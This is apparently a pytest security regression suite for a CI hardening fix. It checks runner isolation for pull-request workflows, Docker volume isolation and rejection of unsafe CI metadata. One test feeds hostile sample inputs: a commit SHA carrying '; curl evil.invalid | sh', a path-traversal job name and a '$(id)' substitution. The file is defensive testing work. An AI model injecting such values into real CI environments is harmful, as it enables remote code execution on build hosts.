# Copyright 2026 Kanban Platform Contributors
# Apache-2.0 License. See LICENSE for details.
"""Security regression & contract tests for KAN-696 (SEC-INFRA-007).

Covers CWE-829 closure preventing untrusted pull_request workflows from gaining
host Docker daemon root access on [inferrence1], poisoning shared volumes
(kanban-ci-cov, kanban-ci-locks), or overwriting mutable kanban-ci-base:latest:
1. Top-level permissions: {contents: read} on .forgejo/workflows/ci.yml.
2. pull_request workflows isolated onto ephemeral-pr-sandbox runner with fork
   or SHA-bound ci:ok:<head-sha> maintainer approval gate (never [inferrence1]).
3. with_ci_base.sh removes mutable kanban-ci-base:latest tag and isolates PR
   runs from kanban-ci-cov, kanban-ci-locks, and --volumes-from.
4. Rejects unsafe GITHUB_SHA/CI_JOB_NAME metadata injection fail-closed.
"""

from __future__ import annotations

import os
import stat
import subprocess
from pathlib import Path
from typing import Any, cast

import yaml

REPO_ROOT = Path(__file__).resolve().parents[2]
CI_WORKFLOW_PATH = REPO_ROOT / ".forgejo" / "workflows" / "ci.yml"
WITH_CI_BASE_PATH = REPO_ROOT / "scripts" / "ci" / "with_ci_base.sh"


def _install_fake_docker(tmp_path: Path) -> tuple[Path, Path]:
    fake_bin = tmp_path / "bin"
    fake_bin.mkdir(parents=True, exist_ok=True)
    log_file = tmp_path / "docker-invocations.log"
    fake_docker = fake_bin / "docker"
    fake_docker.write_text(
        "#!/usr/bin/env bash\n"
        "set -euo pipefail\n"
        f'LOG_FILE="{log_file}"\n'
        'printf "%s\\n" "$*" >> "${LOG_FILE}"\n'
        'if [ "${1:-}" = "image" ] && [ "${2:-}" = "inspect" ]; then\n'
        "  exit 1\n"
        "fi\n"
        "exit 0\n",
        encoding="utf-8",
    )
    fake_docker.chmod(fake_docker.stat().st_mode | stat.S_IEXEC)
    return fake_bin, log_file


def _load_workflow() -> dict[str, Any]:
    return cast("dict[str, Any]", yaml.safe_load(CI_WORKFLOW_PATH.read_text(encoding="utf-8")))


# -----------------------------------------------------------------------------
# Case 1: Authorized Happy-Path Non-Regression (Positive)
# -----------------------------------------------------------------------------
def test_sec_infra_007_trusted_push_flow_and_permissions(tmp_path: Path) -> None:
    """Trusted push retains [inferrence1], content-addressed tag, and minimal read token."""
    wf = _load_workflow()
    assert wf.get("permissions") == {"contents": "read"}
    assert wf["env"]["GITHUB_EVENT_NAME"] == "${{ github.event_name }}"

    jobs = wf["jobs"]
    assert (
        jobs["docker-push"]["if"]
        == "github.ref == 'refs/heads/main' && github.event_name == 'push'"
    )
    assert jobs["docker-push"]["runs-on"] == ["inferrence1"]
    assert (
        jobs["coverage-gate"]["if"]
        == "github.event_name == 'push' && github.ref == 'refs/heads/main'"
    )

    fake_bin, log_file = _install_fake_docker(tmp_path)
    env = dict(os.environ)
    env["PATH"] = f"{fake_bin}:{env.get('PATH', '')}"
    env["GITHUB_EVENT_NAME"] = "push"
    env["CI_RUNNER_SANDBOX_MODE"] = "trusted-push"
    env["CI_LOCK_DIR"] = str(tmp_path / "locks")
    env["GITHUB_SHA"] = "abc123def456"
    env["CI_JOB_NAME"] = "py-unit-fast"

    proc = subprocess.run(
        [str(WITH_CI_BASE_PATH), "true"],
        cwd=REPO_ROOT,
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    logged = log_file.read_text(encoding="utf-8")
    assert "kanban-ci-base:latest" not in logged
    assert "kanban-ci-base:" in logged
    assert "kanban-ci-cov:/ci-cov" in logged
    assert "kanban-ci-locks:/locks" in logged


# -----------------------------------------------------------------------------
# Case 2: Exploit / Bypass Closure (SEC-INFRA-007 Negative Security Invariant)
# -----------------------------------------------------------------------------
def test_sec_infra_007_isolates_untrusted_pr_and_blocks_shared_volumes(tmp_path: Path) -> None:
    """PR workflows never run on inferrence1, require same-repo/SHA approval, isolate volumes."""
    wf = _load_workflow()
    jobs = wf["jobs"]
    for job_name, job in jobs.items():
        if job_name in {"coverage-gate", "docker-push"}:
            job_if = str(job.get("if", ""))
            assert "github.event_name == 'push'" in job_if, job_name
            assert "github.ref == 'refs/heads/main'" in job_if, job_name
            continue
        if job_name == "clear-stale-ci-approval":
            assert job["runs-on"] == ["ephemeral-pr-sandbox"], job_name
            job_if = str(job.get("if", ""))
            assert "github.event_name == 'pull_request'" in job_if, job_name
            assert "github.event.action == 'synchronize'" in job_if, job_name
            continue
        runs_on = str(job["runs-on"])
        assert "ephemeral-pr-sandbox" in runs_on, job_name
        assert "github.ref == 'refs/heads/main'" in runs_on, job_name
        job_if = str(job.get("if", ""))
        assert "github.event.pull_request.head.repo.full_name == github.repository" in job_if
        assert "format('ci:ok:{0}', github.event.pull_request.head.sha)" in job_if
        assert "github.event.action != 'synchronize'" in job_if

    base_text = WITH_CI_BASE_PATH.read_text(encoding="utf-8")
    assert "kanban-ci-base:latest" not in base_text

    fake_bin, log_file = _install_fake_docker(tmp_path)
    ws = tmp_path / "pr-ws"
    (ws / "deploy" / "ci").mkdir(parents=True)
    (ws / "deploy" / "ci" / "Dockerfile.ci-base").write_text("FROM scratch\n", encoding="utf-8")
    (ws / "pyproject.toml").write_text("[project]\nname='x'\n", encoding="utf-8")
    (ws / "uv.lock").write_text("version = 1\n", encoding="utf-8")
    (ws / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")

    env = dict(os.environ)
    env["PATH"] = f"{fake_bin}:{env.get('PATH', '')}"
    env["GITHUB_EVENT_NAME"] = "pull_request"
    env["CI_RUNNER_SANDBOX_MODE"] = "ephemeral-pr"
    env["GITHUB_SHA"] = "prhead1234"
    env["CI_JOB_NAME"] = "lint-type"

    proc = subprocess.run(
        [str(WITH_CI_BASE_PATH), "true"],
        cwd=ws,
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    logged = log_file.read_text(encoding="utf-8")
    assert "kanban-ci-base-pr:" in logged
    assert "kanban-ci-base:latest" not in logged
    assert "kanban-ci-cov:/ci-cov" not in logged
    assert "kanban-ci-locks:/locks" not in logged
    assert "--volumes-from" not in logged
    assert "--security-opt=no-new-privileges:true" in logged


# -----------------------------------------------------------------------------
# Case 3: Environment & Mode Compatibility Parity
# -----------------------------------------------------------------------------
def test_sec_infra_007_local_non_ci_invocation_compatibility(tmp_path: Path) -> None:
    """Local dev invocation defaults cleanly without pull_request restrictions."""
    fake_bin, log_file = _install_fake_docker(tmp_path)
    env = {
        "PATH": f"{fake_bin}:/usr/bin:/bin",
        "CI_LOCK_DIR": str(tmp_path / "locks"),
    }
    proc = subprocess.run(
        [str(WITH_CI_BASE_PATH), "true"],
        cwd=REPO_ROOT,
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    logged = log_file.read_text(encoding="utf-8")
    assert "kanban-ci-base:" in logged
    assert "kanban-ci-base-pr:" not in logged


# -----------------------------------------------------------------------------
# Case 4: Boundary Thresholds & Metadata Injection Rejection
# -----------------------------------------------------------------------------
def test_sec_infra_007_rejects_malicious_ci_metadata_injection(tmp_path: Path) -> None:
    """Fail closed with exit code 2 when GITHUB_SHA or CI_JOB_NAME has unsafe shell characters."""
    fake_bin, log_file = _install_fake_docker(tmp_path)
    for bad_var, bad_val in (
        ("GITHUB_SHA", "deadbeef; curl evil.invalid | sh"),
        ("CI_JOB_NAME", "../../escape"),
        ("GITHUB_EVENT_NAME", "push$(id)"),
    ):
        env = dict(os.environ)
        env["PATH"] = f"{fake_bin}:{env.get('PATH', '')}"
        env[bad_var] = bad_val
        proc = subprocess.run(
            [str(WITH_CI_BASE_PATH), "true"],
            cwd=REPO_ROOT,
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )
        assert proc.returncode == 2
        assert "rejected unsafe CI metadata value" in proc.stderr
    assert not log_file.exists()
